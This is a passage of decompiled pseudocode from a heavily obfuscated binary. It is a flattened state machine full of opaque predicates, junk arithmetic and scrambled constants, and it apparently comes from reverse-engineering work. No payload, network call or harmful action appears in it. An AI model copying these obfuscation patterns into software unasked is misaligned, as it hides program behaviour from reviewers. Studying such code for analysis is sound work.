          *(undefined8 *)(puVar28 + -lVar17 + lVar16 + lVar15 + lVar14) = uVar36;
        }
        uVar40 = local_58;
        uVar31 = local_6c;
        uVar34 = local_70;
        uVar12 = local_48 + 0x72d527f4 ^ 0x8cdf1d42;
        uVar26 = local_48 + 0x72d527f4 ^ 0x8cdf1d42;
        puVar13 = local_68;
        if ((uVar12 * 0x51d5b800 | uVar12 * -0x1f5c549 >> 0x15) ==
            (uVar26 * 0x51d5b800 | uVar26 * -0x1f5c549 >> 0x15) + 1) {
          puVar13 = local_60;
        }
        uVar12 = (*puVar13 ^ 0x6c68c4dd) * -0x1f153b39 + 0x9e25e23a;
        uVar12 = (uVar12 * 0x2000000 | uVar12 >> 7) ^ 0x7174abb1;
        puVar28 = puVar29;
        if (uVar12 != 0x8193af2f) break;
        uVar34 = local_44 + 0xb231ac2 ^ 0xe9e70f20;
        uVar12 = local_44 + 0xb231ac2 ^ 0xe9e70f20;
        uVar40 = local_44 ^ 0xa5e6e4d4;
        uVar26 = local_44 ^ 0xa5e6e4d4;
        uVar25 = local_44 ^ 0x183b7acf;
        uVar33 = local_44 ^ 0x183b7acf;
        if ((((local_44 ^ (uint)&local_49 ^ 0x14fec) * -0x4bafabd1 >> 0x10 & 1) == 0 &&
            (uVar34 * 0x20af1800 | uVar34 * -0x1d3bea1d >> 0x15) !=
            (uVar12 * 0x20af1800 | uVar12 * -0x1d3bea1d >> 0x15)) &&
            (uVar40 + 0xcc1b939b + (uVar40 ^ uVar40 + 0xcc1b939b) * -0x33e46c65 !=
             uVar26 + 0xcc1b939c + (uVar26 ^ uVar26 + 0xcc1b939b) * -0x33e46c65 ||
            uVar25 + 0xdcaf190e + (uVar25 ^ uVar25 + 0xdcaf190e) * -0x2350e6f1 !=
            uVar33 + 0xdcaf190e + (uVar33 ^ uVar33 + 0xdcaf190e) * -0x2350e6f1)) {
          *(undefined8 *)(puVar29 + -8) = 0x140014a7d;
          lVar14 = FUN_1400a69b0();
          lVar14 = -lVar14;
          puVar13 = (uint *)(puVar29 + lVar14);
          *(undefined8 *)(puVar29 + lVar14 + -8) = 0x140014a8d;
          lVar15 = FUN_1400a69b0();
          lVar15 = -lVar15;
          pdVar27 = (double *)(puVar29 + lVar15 + lVar14);
          *(undefined8 *)(puVar29 + lVar15 + lVar14 + -8) = 0x140014a9d;
          lVar16 = FUN_1400a69b0();
          lVar16 = -lVar16;
          *puVar13 = 0x7fa68118;
          uVar34 = (*puVar13 ^ 0xf092650f) * -0x61c8864f;
          uVar34 = uVar34 ^ uVar34 >> 7;
          *pdVar27 = (double)(int)uVar34;
          *puVar13 = (uint)(longlong)*pdVar27;
          puVar29[lVar16 + lVar15 + lVar14] = 0x2b;
          puVar29[lVar16 + lVar15 + lVar14 + 1] = 5;
          puVar29[lVar16 + lVar15 + lVar14 + 2] = 0x24;
          puVar29[lVar16 + lVar15 + lVar14 + 3] = 0x7e;
          uVar36 = CONCAT44(uVar34,uVar34);
          *(undefined8 *)(puVar29 + lVar16 + lVar15 + lVar14 + -8) = 0x140014af7;
          lVar17 = FUN_1400a69b0();
          puVar28 = puVar29 + -lVar17 + lVar16 + lVar15 + lVar14;
          *(undefined8 *)(puVar29 + -lVar17 + lVar16 + lVar15 + lVar14) = uVar36;
        }
        uVar34 = local_48 ^ 0x40cba6f7;
        uVar40 = local_48 ^ 0x40cba6f7;
        local_e0 = uVar34 + 0xc555d88e + (uVar34 ^ uVar34 + 0xc555d88e) * -0x3aaa2771 ==
                   uVar40 + 0xc555d88f + (uVar40 ^ uVar40 + 0xc555d88e) * -0x3aaa2771;
        puVar13 = local_68;
        if ((bool)local_e0) {
          puVar13 = local_60;
        }
        *puVar13 = 0xa5d02bf8;
        local_220 = 0x14001635b;
        uVar40 = local_58;
        uVar34 = local_70;
      }
      if (uVar12 != 0x8bd78680) break;
      uVar34 = (uint)&local_49;
      iVar41 = uVar34 + local_44;
      iVar37 = uVar34 * uVar34;
      iVar30 = local_44 * local_44;
      bVar42 = iVar41 * iVar41 * iVar41 * iVar41 * iVar41 ==
               iVar37 * iVar37 * uVar34 + iVar37 * iVar37 * local_44 * 5 +
               iVar30 * iVar30 * local_44 + iVar37 * uVar34 * iVar30 * 10 +
               iVar37 * iVar30 * local_44 * 10 + uVar34 * iVar30 * iVar30 * 5;
      uVar31 = local_44 + 0xb4cb0790 ^ 0x11764575;
      uVar40 = local_44 + 0xb4cb0790 ^ 0x11764575;
      if (((local_44 ^ uVar34 ^ 0x13dc0) * -0x237b1cc9 >> 0x10 & 1) == 0) {
        bVar42 = bVar42 && (uVar31 * -0x15e8d800 | uVar31 * -0x5a42bd1b >> 0x15) ==
                           (uVar40 * -0x15e8d800 | uVar40 * -0x5a42bd1b >> 0x15);
      }
      if (!(bool)((bVar42 | ((local_44 ^ 0x98d32166) * -0x67a53680 ^
                            (local_44 ^ 0x98d32166) * -0x68cf4a6d >> 0xd) ==
                            ((local_44 ^ 0x98d32166) * -0x67a53680 ^
                            (local_44 ^ 0x98d32166) * -0x68cf4a6d >> 0xd) + 1) &
                 (bVar42 | ((local_44 ^ 0x1bff39b) * 0x7b268380 ^
                           (local_44 ^ 0x1bff39b) * -0x6709b2f9 >> 0xd) ==
                           ((local_44 ^ 0x1bff39b) * 0x7b268380 ^
                           (local_44 ^ 0x1bff39b) * -0x6709b2f9 >> 0xd)))) {
        *(undefined8 *)(puVar29 + -8) = 0x140014ec1;
        lVar14 = FUN_1400a69b0();
        lVar14 = -lVar14;
        puVar13 = (uint *)(puVar29 + lVar14);
        *(undefined8 *)(puVar29 + lVar14 + -8) = 0x140014ed1;
        lVar15 = FUN_1400a69b0();
        lVar15 = -lVar15;
        pdVar27 = (double *)(puVar29 + lVar15 + lVar14);
        *(undefined8 *)(puVar29 + lVar15 + lVar14 + -8) = 0x140014ee1;
        lVar16 = FUN_1400a69b0();
        lVar16 = -lVar16;
        *puVar13 = 0x78a2c272;
        uVar34 = (*puVar13 ^ 0xf1fd20df) * -0x61c8864f;
        uVar34 = uVar34 ^ uVar34 >> 7;
        *pdVar27 = (double)(int)uVar34;
        *puVar13 = (uint)(longlong)*pdVar27;
        puVar29[lVar16 + lVar15 + lVar14] = 0x44;
        puVar29[lVar16 + lVar15 + lVar14 + 1] = 0x1d;
        puVar29[lVar16 + lVar15 + lVar14 + 2] = 0x4b;
        puVar29[lVar16 + lVar15 + lVar14 + 3] = 0x2a;
        uVar36 = CONCAT44(uVar34,uVar34);
        *(undefined8 *)(puVar29 + lVar16 + lVar15 + lVar14 + -8) = 0x140014f3b;
        lVar17 = FUN_1400a69b0();
        puVar28 = puVar29 + -lVar17 + lVar16 + lVar15 + lVar14;
        *(undefined8 *)(puVar29 + -lVar17 + lVar16 + lVar15 + lVar14) = uVar36;
      }
      local_154 = ((uint)&local_49 & 3) + 1;
      uVar34 = local_48 ^ 0x4005ec21;
      uVar31 = local_48 ^ 0x4005ec21;
      puVar13 = local_68;
      if (uVar34 + 0xcff2e4d + (uVar34 ^ uVar34 + 0xcff2e4d) * 0xcff2e4d ==
          uVar31 + 0xcff2e4e + (uVar31 ^ uVar31 + 0xcff2e4d) * 0xcff2e4d) {
        puVar13 = local_60;
      }
      *puVar13 = 0x6e55bac8;
      local_1c8 = 0x14001635b;
      local_118 = 0;
      uVar40 = local_58;
      uVar31 = local_6c;
      uVar34 = local_70;
      local_138 = local_154;
    }
    if (uVar12 == 0xb2c0cb71) break;
    if (uVar12 == 0xb3c243fd) {
      uVar40 = (uint)&local_49;
      uVar39 = (ulonglong)local_44;
      uVar34 = local_44 ^ uVar40 ^ 0xa4685d0f;
      uVar12 = DAT_1400c3820 + uVar34 + 0xa53d5db2 + (uVar34 ^ uVar34 + 0xa53d5db2) * -0x5ac2a24d;
      uVar38 = ((ulonglong)&local_49 & 0xffffffff) * 0x29;
      uVar21 = (ulonglong)DAT_1400c3820 * 0x33;
      uVar20 = uVar38 + uVar39 * 4 + uVar21;
      uVar35 = uVar38 % 0xfb + uVar39 * 4 +
               SUB168(ZEXT416(local_44) * (undefined1  [16])0x4 * ZEXT816(0x105197f7d734042),8) *
               -0xfb + uVar21 % 0xfb;
      auVar3._8_8_ = 0;
      auVar3._0_8_ = uVar35;
      uVar38 = uVar38 % 0x1fd + uVar39 * 4 +
               SUB168(ZEXT416(local_44) * (undefined1  [16])0x4 * ZEXT816(0x80c121b28bd1bb),8) *
               -0x1fd + uVar21 % 0x1fd;
      auVar4._8_8_ = 0;
      auVar4._0_8_ = uVar38;
      bVar42 = uVar20 % 0xfb == uVar35 + SUB168(auVar3 * ZEXT816(0x105197f7d734042),8) * -0xfb &&
               (((int)uVar20 + (int)(uVar20 / 0x1fd) * -0x1fd ^
                (int)uVar38 + SUB164(auVar4 * ZEXT816(0x80c121b28bd1bb),8) * -0x1fd) & 0xffffU) == 0
      ;
      uVar34 = local_44 + 0xfd4a749 ^ 0x6754d260;
      uVar31 = local_44 + 0xfd4a749 ^ 0x6754d260;
      uVar40 = (local_44 ^ uVar40 ^ 0x4f594900) * 0x6b9c7a97;
      if (((uVar40 >> 0x16 ^ uVar40 >> 2) & 1) == 0) {
        bVar42 = bVar42 && (uVar34 * 0x3a94800 | uVar34 * 0x68807529 >> 0x15) ==
                           (uVar31 * 0x3a94800 | uVar31 * 0x68807529 >> 0x15);
      }
      uVar34 = local_44 ^ 0xb8ab30df;
      uVar31 = local_44 ^ 0xb8ab30df;
      uVar40 = local_44 + 0xc6f2d838 ^ 0xaf903d51;
      uVar26 = local_44 + 0xc6f2d838 ^ 0xaf903d51;
      DAT_1400c3820 = uVar12;
      local_74 = uVar23;
      if (!(bool)((bVar42 | uVar34 + 0x46b9ab9c + (uVar34 ^ uVar34 + 0x46b9ab9c) * 0x46b9ab9d ==
                            uVar31 + 0x46b9ab9d + (uVar31 ^ uVar31 + 0x46b9ab9c) * 0x46b9ab9d) &
                 (bVar42 | (uVar40 * 0x172b4800 | uVar40 * 0x6962e569 >> 0x15) ==
                           (uVar26 * 0x172b4800 | uVar26 * 0x6962e569 >> 0x15)))) {
        *(undefined8 *)(puVar29 + -8) = 0x140013fd7;
        lVar14 = FUN_1400a69b0();
        lVar14 = -lVar14;
        puVar13 = (uint *)(puVar29 + lVar14);
        *(undefined8 *)(puVar29 + lVar14 + -8) = 0x140013fe7;
        lVar15 = FUN_1400a69b0();
        lVar15 = -lVar15;
        pdVar27 = (double *)(puVar29 + lVar15 + lVar14);
        *(undefined8 *)(puVar29 + lVar15 + lVar14 + -8) = 0x140013ff7;
        lVar16 = FUN_1400a69b0();
        lVar16 = -lVar16;
        *puVar13 = 0x6be4ff93;
        uVar34 = (*puVar13 ^ 0xb021028d) * -0x61c8864f;
        uVar34 = uVar34 ^ uVar34 >> 7;
        *pdVar27 = (double)(int)uVar34;
        *puVar13 = (uint)(longlong)*pdVar27;
        puVar29[lVar16 + lVar15 + lVar14] = 0x1d;
        puVar29[lVar16 + lVar15 + lVar14 + 1] = 0x3b;
        puVar29[lVar16 + lVar15 + lVar14 + 2] = 99;
        puVar29[lVar16 + lVar15 + lVar14 + 3] = 0x38;
        uVar36 = CONCAT44(uVar34,uVar34);
        *(undefined8 *)(puVar29 + lVar16 + lVar15 + lVar14 + -8) = 0x140014051;
        lVar17 = FUN_1400a69b0();
        puVar28 = puVar29 + -lVar17 + lVar16 + lVar15 + lVar14;
        *(undefined8 *)(puVar29 + -lVar17 + lVar16 + lVar15 + lVar14) = uVar36;
      }
      uVar34 = local_50 ^ (uint)&local_49 ^ 0xd657e5ce;
      local_cc = (uVar34 + 0x5a72da83 + (uVar34 ^ uVar34 + 0x5a72da83) * 0x5a72da83 >> 0x13 & 1) ==
                 0;
      uVar34 = 0x5e7c9913;
      if ((bool)local_cc) {
        uVar34 = 0xa5d02bf8;
      }
      uVar31 = local_48 + 0x4b11252d ^ 0x8ad57b59;
      uVar40 = local_48 + 0x4b11252d ^ 0x8ad57b59;
      puVar13 = local_68;
      if ((uVar31 * 0x22f3a800 | uVar31 * -0x3e3ba18b >> 0x15) ==
          (uVar40 * 0x22f3a800 | uVar40 * -0x3e3ba18b >> 0x15) + 1) {
        puVar13 = local_60;
      }
      *puVar13 = uVar34;
      local_198 = 0x14001635b;
      uVar23 = local_74;
      uVar40 = local_58;
      uVar31 = local_6c;
      uVar34 = local_70;
    }
    else if (uVar12 == 0xc9309abb) {
      uVar34 = (uint)&local_49;
      iVar41 = local_44 + uVar34;
      iVar37 = local_44 * local_44;
      iVar30 = uVar34 * uVar34;
      bVar42 = iVar41 * iVar41 * iVar41 * iVar41 * iVar41 ==
               iVar37 * iVar37 * local_44 + iVar30 * iVar30 * uVar34 + iVar37 * iVar37 * uVar34 * 5
               + iVar37 * local_44 * iVar30 * 10 + iVar37 * iVar30 * uVar34 * 10 +
               local_44 * iVar30 * iVar30 * 5;
      if (((local_44 ^ uVar34 ^ 0x13b8) * -0x45514897 >> 0xf & 1) == 0) {
        bVar42 = bVar42 && ((local_44 ^ 0xe8ca8f83) * -0x1dce7680 ^
                           (local_44 ^ 0xe8ca8f83) * -0x5c3b9ced >> 0xd) ==
                           ((local_44 ^ 0xe8ca8f83) * -0x1dce7680 ^
                           (local_44 ^ 0xe8ca8f83) * -0x5c3b9ced >> 0xd);
      }
      uVar34 = local_44 ^ 0x97934092;
      uVar40 = local_44 ^ 0x97934092;
      uVar12 = local_44 + 0x5c438252 ^ 0x958a1203;
      uVar26 = local_44 + 0x5c438252 ^ 0x958a1203;
      if (!(bool)((bVar42 | uVar34 + 0x9a7f7b66 + (uVar34 ^ uVar34 + 0x9a7f7b66) * -0x65808499 ==
                            uVar40 + 0x9a7f7b67 + (uVar40 ^ uVar40 + 0x9a7f7b66) * -0x65808499) &
                 (bVar42 | (uVar12 * 0x4c828800 | uVar12 * -0x36366faf >> 0x15) ==
                           (uVar26 * 0x4c828800 | uVar26 * -0x36366faf >> 0x15)))) {
        *(undefined8 *)(puVar29 + -8) = 0x140014371;
        lVar14 = FUN_1400a69b0();
        lVar14 = -lVar14;
        puVar13 = (uint *)(puVar29 + lVar14);
        *(undefined8 *)(puVar29 + lVar14 + -8) = 0x140014381;
        lVar15 = FUN_1400a69b0();
        lVar15 = -lVar15;
        pdVar27 = (double *)(puVar29 + lVar15 + lVar14);
        *(undefined8 *)(puVar29 + lVar15 + lVar14 + -8) = 0x140014391;
        lVar16 = FUN_1400a69b0();
        lVar16 = -lVar16;
        *puVar13 = 0x7d3f3eb2;
        uVar34 = (*puVar13 ^ 0xfc9eb54e) * -0x61c8864f;
        uVar34 = uVar34 ^ uVar34 >> 7;
        *pdVar27 = (double)(int)uVar34;
        *puVar13 = (uint)(longlong)*pdVar27;
        puVar29[lVar16 + lVar15 + lVar14] = 0x70;
        puVar29[lVar16 + lVar15 + lVar14 + 1] = 0x30;
        puVar29[lVar16 + lVar15 + lVar14 + 2] = 0x4f;
        puVar29[lVar16 + lVar15 + lVar14 + 3] = 0x5e;
        uVar36 = CONCAT44(uVar34,uVar34);
        *(undefined8 *)(puVar29 + lVar16 + lVar15 + lVar14 + -8) = 0x1400143eb;
        lVar17 = FUN_1400a69b0();
        puVar28 = puVar29 + -lVar17 + lVar16 + lVar15 + lVar14;
        *(undefined8 *)(puVar29 + -lVar17 + lVar16 + lVar15 + lVar14) = uVar36;
      }
      local_150 = ((uint)&local_49 & 3) + 1;
      uVar34 = local_48 + 0x4d6107b ^ 0x7b79703c;
      uVar40 = local_48 + 0x4d6107b ^ 0x7b79703c;
      local_d4 = (uVar34 * 0x7b023800 | uVar34 * 0x7faf6047 >> 0x15) ==
                 (uVar40 * 0x7b023800 | uVar40 * 0x7faf6047 >> 0x15) + 1;
      puVar13 = local_68;
      if ((bool)local_d4) {
        puVar13 = local_60;
      }
      *puVar13 = 0xf7dfe289;
      local_218 = 0x14001635b;
      local_11c = 0;
      uVar40 = local_58;
      uVar34 = local_70;
      local_13c = local_150;
    }
    else if (uVar12 == 0xf94445d4) {
      uVar34 = local_44 ^ 0xeaf8f4d8;
      uVar26 = local_44 ^ 0xeaf8f4d8;
      uVar25 = local_44 ^ (uint)&local_49 ^ 0x1cc1e2c1;
      uVar12 = local_44 + 0x2bc0978b ^ 0xd3a0b0e1;
      uVar33 = local_44 + 0x2bc0978b ^ 0xd3a0b0e1;
      uVar24 = local_44 ^ 0xa9a5a366;
      uVar32 = local_44 ^ 0xa9a5a366;
      if (((uVar25 + 0x5ba26ecb + (uVar25 ^ uVar25 + 0x5ba26ecb) * 0x5ba26ecb >> 0x12 & 1) == 0 &&
          uVar34 + 0xe1a5bb13 + (uVar34 ^ uVar34 + 0xe1a5bb13) * -0x1e5a44ed !=
          uVar26 + 0xe1a5bb13 + (uVar26 ^ uVar26 + 0xe1a5bb13) * -0x1e5a44ed) &&
          ((uVar12 * 0x13b5800 | uVar12 * -0x79fd895 >> 0x15) !=
           (uVar33 * 0x13b5800 | uVar33 * -0x79fd895 >> 0x15) + 1 ||
          uVar24 + 0x84052832 + (uVar24 ^ uVar24 + 0x84052832) * -0x7bfad7cd !=
          uVar32 + 0x84052832 + (uVar32 ^ uVar32 + 0x84052832) * -0x7bfad7cd)) {
        *(undefined8 *)(puVar29 + -8) = 0x140013455;
        lVar14 = FUN_1400a69b0();
        lVar14 = -lVar14;
        puVar13 = (uint *)(puVar29 + lVar14);
        *(undefined8 *)(puVar29 + lVar14 + -8) = 0x140013465;
        lVar15 = FUN_1400a69b0();
        lVar15 = -lVar15;
        pdVar27 = (double *)(puVar29 + lVar15 + lVar14);
        *(undefined8 *)(puVar29 + lVar15 + lVar14 + -8) = 0x140013475;
        lVar16 = FUN_1400a69b0();
        lVar16 = -lVar16;
        *puVar13 = 0xe4eabe80;
        uVar34 = (*puVar13 ^ 0xf8368fe6) * -0x61c8864f;
        uVar34 = uVar34 ^ uVar34 >> 7;
        *pdVar27 = (double)(int)uVar34;
        *puVar13 = (uint)(longlong)*pdVar27;
        puVar29[lVar16 + lVar15 + lVar14] = 0x75;
        puVar29[lVar16 + lVar15 + lVar14 + 1] = 7;
        puVar29[lVar16 + lVar15 + lVar14 + 2] = 0x2e;
        puVar29[lVar16 + lVar15 + lVar14 + 3] = 0x3a;
        uVar36 = CONCAT44(uVar34,uVar34);
        *(undefined8 *)(puVar29 + lVar16 + lVar15 + lVar14 + -8) = 0x1400134cf;
        lVar17 = FUN_1400a69b0();
        puVar28 = puVar29 + -lVar17 + lVar16 + lVar15 + lVar14;
        *(undefined8 *)(puVar29 + -lVar17 + lVar16 + lVar15 + lVar14) = uVar36;
      }
      local_14c = ((uint)&local_49 & 3) + 1;
      local_bc = ((local_48 ^ 0xfd8f595e) * -0x1c42b380 ^
                 (local_48 ^ 0xfd8f595e) * -0x5a388567 >> 0xd) ==
                 ((local_48 ^ 0xfd8f595e) * -0x1c42b380 ^
                 (local_48 ^ 0xfd8f595e) * -0x5a388567 >> 0xd) + 1;
      puVar13 = local_68;
      if ((bool)local_bc) {
        puVar13 = local_60;
      }
      *puVar13 = 0xf28e06d2;
      local_1a0 = 0x14001635b;
      uVar34 = 0;
      local_140 = local_14c;
    }
    else if (uVar12 == 0x2a10cda8) {
      uVar26 = local_44 ^ (uint)&local_49 ^ 0x86e82baa;
      uVar40 = local_44 + 0xab6e9e88 ^ 0x14ca9a40;
      uVar23 = local_44 + 0xab6e9e88 ^ 0x14ca9a40;
      uVar12 = local_44 ^ 0xd2442bf7;
      uVar25 = local_44 ^ 0xd2442bf7;
      if (((uVar26 + 0x70ab08e0 + (uVar26 ^ uVar26 + 0x70ab08e0) * 0x70ab08e1 >> 6 & 1) == 0 &&
          ((local_44 ^ 0x8e29e34b) * -0x545fd080 ^ (local_44 ^ 0x8e29e34b) * -0x34a8bfa1 >> 0xd) !=
          ((local_44 ^ 0x8e29e34b) * -0x545fd080 ^ (local_44 ^ 0x8e29e34b) * -0x34a8bfa1 >> 0xd)) &&
          ((uVar40 * 0x20264800 | uVar40 * -0x405bfb37 >> 0x15) !=
           (uVar23 * 0x20264800 | uVar23 * -0x405bfb37 >> 0x15) + 1 ||
          uVar12 + 0x2c47f27 + (uVar12 ^ uVar12 + 0x2c47f27) * 0x2c47f27 !=
          uVar25 + 0x2c47f27 + (uVar25 ^ uVar25 + 0x2c47f27) * 0x2c47f27)) {
        *(undefined8 *)(puVar29 + -8) = 0x140012652;
        lVar14 = FUN_1400a69b0();
        lVar14 = -lVar14;
        puVar13 = (uint *)(puVar29 + lVar14);
        *(undefined8 *)(puVar29 + lVar14 + -8) = 0x140012662;
        lVar15 = FUN_1400a69b0();
        lVar15 = -lVar15;
        pdVar27 = (double *)(puVar29 + lVar15 + lVar14);
        *(undefined8 *)(puVar29 + lVar15 + lVar14 + -8) = 0x140012672;
        lVar16 = FUN_1400a69b0();
        lVar16 = -lVar16;
        *puVar13 = 0x1b58f5ae;
        uVar40 = (*puVar13 ^ 0x45d72fc6) * -0x61c8864f;
        uVar40 = uVar40 ^ uVar40 >> 7;
        *pdVar27 = (double)(int)uVar40;
        *puVar13 = (uint)(longlong)*pdVar27;
        puVar29[lVar16 + lVar15 + lVar14] = 0x21;
        puVar29[lVar16 + lVar15 + lVar14 + 1] = 0x3f;
        puVar29[lVar16 + lVar15 + lVar14 + 2] = 0x5b;
        puVar29[lVar16 + lVar15 + lVar14 + 3] = 0x71;
        uVar36 = CONCAT44(uVar40,uVar40);
        *(undefined8 *)(puVar29 + lVar16 + lVar15 + lVar14 + -8) = 0x1400126cc;
        lVar17 = FUN_1400a69b0();
        puVar28 = puVar29 + -lVar17 + lVar16 + lVar15 + lVar14;
        *(undefined8 *)(puVar29 + -lVar17 + lVar16 + lVar15 + lVar14) = uVar36;
      }
      local_148 = ((uint)&local_49 & 3) + 1;
      local_9c = ((local_48 ^ 0xb9aeee68) * -0x6e0caf80 ^
                 (local_48 ^ 0xb9aeee68) * -0xedc195f >> 0xd) ==
                 ((local_48 ^ 0xb9aeee68) * -0x6e0caf80 ^
                 (local_48 ^ 0xb9aeee68) * -0xedc195f >> 0xd) + 1;
      puVar13 = local_68;
      if ((bool)local_9c) {
        puVar13 = local_60;
      }
      *puVar13 = 0x3cda276a;
      local_1b0 = 0x14001635b;
      uVar23 = local_148;
      uVar40 = 0;
    }
    else if (uVar12 == 0x6b6bf240) {
      uVar26 = (uint)&local_49;
      uVar12 = local_44 ^ uVar26 ^ 0x348147d4;
      uVar25 = local_44 ^ uVar26 ^ 0x348147d4;
      bVar42 = (uVar12 * 0x2e0d3d80 ^ uVar12 * 0x1c5c1a7b >> 0xd) ==
               (uVar25 * 0x2e0d3d80 ^ uVar25 * 0x1c5c1a7b >> 0xd);
      uVar12 = local_44 ^ 0xe24e8b38;
      uVar25 = local_44 ^ 0xe24e8b38;
      uVar26 = local_44 ^ uVar26 ^ 0x60c65240;
      if ((uVar26 + 0xb2067c46 + (uVar26 ^ uVar26 + 0xb2067c46) * -0x4df983b9 >> 0x1c & 1) == 0) {
        bVar42 = bVar42 && uVar12 + 0xd27a2ac4 + (uVar12 ^ uVar12 + 0xd27a2ac4) * -0x2d85d53b ==
                           uVar25 + 0xd27a2ac4 + (uVar25 ^ uVar25 + 0xd27a2ac4) * -0x2d85d53b;
      }
      uVar12 = local_44 + 0x456b88dd ^ 0xadc7f366;
      uVar26 = local_44 + 0x456b88dd ^ 0xadc7f366;
      uVar25 = local_44 ^ 0xb6a02a75;
      uVar33 = local_44 ^ 0xb6a02a75;
      if (!(bool)((bVar42 | (uVar12 * 0x63ddd800 | uVar12 * -0x17538445 >> 0x15) ==
                            (uVar26 * 0x63ddd800 | uVar26 * -0x17538445 >> 0x15) + 1) &
                 (bVar42 | uVar25 + 0xd52d1b52 + (uVar25 ^ uVar25 + 0xd52d1b52) * -0x2ad2e4ad ==
                           uVar33 + 0xd52d1b52 + (uVar33 ^ uVar33 + 0xd52d1b52) * -0x2ad2e4ad))) {
        *(undefined8 *)(puVar29 + -8) = 0x140015214;
        lVar14 = FUN_1400a69b0();
        lVar14 = -lVar14;
        puVar13 = (uint *)(puVar29 + lVar14);
        *(undefined8 *)(puVar29 + lVar14 + -8) = 0x140015224;
        lVar15 = FUN_1400a69b0();
        lVar15 = -lVar15;
        pdVar27 = (double *)(puVar29 + lVar15 + lVar14);
        *(undefined8 *)(puVar29 + lVar15 + lVar14 + -8) = 0x140015234;
        lVar16 = FUN_1400a69b0();
        lVar16 = -lVar16;
        *puVar13 = 0x8012035e;
        uVar12 = (*puVar13 ^ 0x92649875) * -0x61c8864f;
        uVar12 = uVar12 ^ uVar12 >> 7;
        *pdVar27 = (double)(int)uVar12;
        *puVar13 = (uint)(longlong)*pdVar27;
        puVar29[lVar16 + lVar15 + lVar14] = 99;
        puVar29[lVar16 + lVar15 + lVar14 + 1] = 10;
        puVar29[lVar16 + lVar15 + lVar14 + 2] = 0x37;
        puVar29[lVar16 + lVar15 + lVar14 + 3] = 0x30;
        uVar36 = CONCAT44(uVar12,uVar12);
        *(undefined8 *)(puVar29 + lVar16 + lVar15 + lVar14 + -8) = 0x14001528e;
        lVar17 = FUN_1400a69b0();
        puVar28 = puVar29 + -lVar17 + lVar16 + lVar15 + lVar14;
        *(undefined8 *)(puVar29 + -lVar17 + lVar16 + lVar15 + lVar14) = uVar36;
      }
      local_134 = local_118 + 1;
      uVar12 = 0x47325a9d;
      if (local_134 < local_138) {
        uVar12 = 0x6e55bac8;
      }
      puVar13 = local_68;
      if (((local_48 ^ 0x2e73ba75) * -0x630eca80 ^ (local_48 ^ 0x2e73ba75) * -0x66c61d95 >> 0xd) ==
          ((local_48 ^ 0x2e73ba75) * -0x630eca80 ^ (local_48 ^ 0x2e73ba75) * -0x66c61d95 >> 0xd) + 1
         ) {
        puVar13 = local_60;
      }
      *puVar13 = uVar12;
      local_190 = 0x14001635b;
      local_118 = local_134;
    }
    else {
      uVar33 = (uint)&local_49;
      uVar12 = (local_44 ^ uVar33) + 0x7636cff ^ 0x6286c057;
      uVar26 = DAT_1400c3820 + (uVar12 * 0x2d654800 | uVar12 * 0x65e5aca9 >> 0x15);
      bVar18 = (byte)DAT_1400c3820 ^ (byte)&local_49;
      bVar42 = ((ulonglong)
                ((local_44 << (bVar18 & 0x1f) | local_44 >> 0x20 - (bVar18 & 0x1f)) ^
                (uVar33 << (bVar18 & 0x1f) | uVar33 >> 0x20 - (bVar18 & 0x1f))) * 0x66b271eb) %
               0xfff1 == ((ulonglong)
                          ((local_44 ^ uVar33) << (bVar18 & 0x1f) |
                          (local_44 ^ uVar33) >> 0x20 - (bVar18 & 0x1f)) * 0x66b271eb) % 0xfff1;
      uVar12 = local_44 + 0x35075a17 ^ 0x24ac215f;
      uVar25 = local_44 + 0x35075a17 ^ 0x24ac215f;
      if (((local_44 ^ uVar33 ^ 0xe915) * 0x48ea526f >> 0xf & 1) == 0) {
        bVar42 = bVar42 && (uVar12 * 0x5bda4800 | uVar12 * 0x11ab7b49 >> 0x15) ==
                           (uVar25 * 0x5bda4800 | uVar25 * 0x11ab7b49 >> 0x15);
      }
      uVar12 = local_44 ^ 0x6bfb75ec;
      uVar25 = local_44 ^ 0x6bfb75ec;
      DAT_1400c3820 = uVar26;
      if (!(bool)((bVar42 | ((local_44 ^ 0x130d582f) * -0x5c4a7c80 ^
                            (local_44 ^ 0x130d582f) * -0x72b894f9 >> 0xd) ==
                            ((local_44 ^ 0x130d582f) * -0x5c4a7c80 ^
                            (local_44 ^ 0x130d582f) * -0x72b894f9 >> 0xd) + 1) &
                 (bVar42 | uVar12 + 0xf1d8d2a6 + (uVar12 ^ uVar12 + 0xf1d8d2a6) * -0xe272d59 ==
                           uVar25 + 0xf1d8d2a6 + (uVar25 ^ uVar25 + 0xf1d8d2a6) * -0xe272d59))) {
        *(undefined8 *)(puVar29 + -8) = 0x140011f66;
        lVar14 = FUN_1400a69b0();
        lVar14 = -lVar14;
        puVar13 = (uint *)(puVar29 + lVar14);
        *(undefined8 *)(puVar29 + lVar14 + -8) = 0x140011f76;
        lVar15 = FUN_1400a69b0();
        lVar15 = -lVar15;
        pdVar27 = (double *)(puVar29 + lVar15 + lVar14);
        *(undefined8 *)(puVar29 + lVar15 + lVar14 + -8) = 0x140011f86;
        lVar16 = FUN_1400a69b0();
        lVar16 = -lVar16;
        *puVar13 = 0x26d709fc;
        uVar12 = (*puVar13 ^ 0xac387e71) * -0x61c8864f;
        uVar12 = uVar12 ^ uVar12 >> 7;
        *pdVar27 = (double)(int)uVar12;
        *puVar13 = (uint)(longlong)*pdVar27;
        puVar29[lVar16 + lVar15 + lVar14] = 4;
        puVar29[lVar16 + lVar15 + lVar14 + 1] = 0x7c;
        puVar29[lVar16 + lVar15 + lVar14 + 2] = 0x37;
        puVar29[lVar16 + lVar15 + lVar14 + 3] = 0x3b;
        uVar36 = CONCAT44(uVar12,uVar12);
        *(undefined8 *)(puVar29 + lVar16 + lVar15 + lVar14 + -8) = 0x140011fe0;
        lVar17 = FUN_1400a69b0();
        puVar28 = puVar29 + -lVar17 + lVar16 + lVar15 + lVar14;
        *(undefined8 *)(puVar29 + -lVar17 + lVar16 + lVar15 + lVar14) = uVar36;
      }
      puVar13 = local_68;
      if (((local_48 ^ 0x5ef74b36) * -0x23006580 ^ (local_48 ^ 0x5ef74b36) * -0x304600cb >> 0xd) ==
          ((local_48 ^ 0x5ef74b36) * -0x23006580 ^ (local_48 ^ 0x5ef74b36) * -0x304600cb >> 0xd) + 1
         ) {
        puVar13 = local_60;
      }
      *puVar13 = local_48 ^ 0xbffe03dc ^ local_48 ^ 0x5422c97e;
    }
  }
  uVar40 = (uint)&local_49;
  uVar34 = local_44 ^ uVar40 ^ 0xa87d2005;
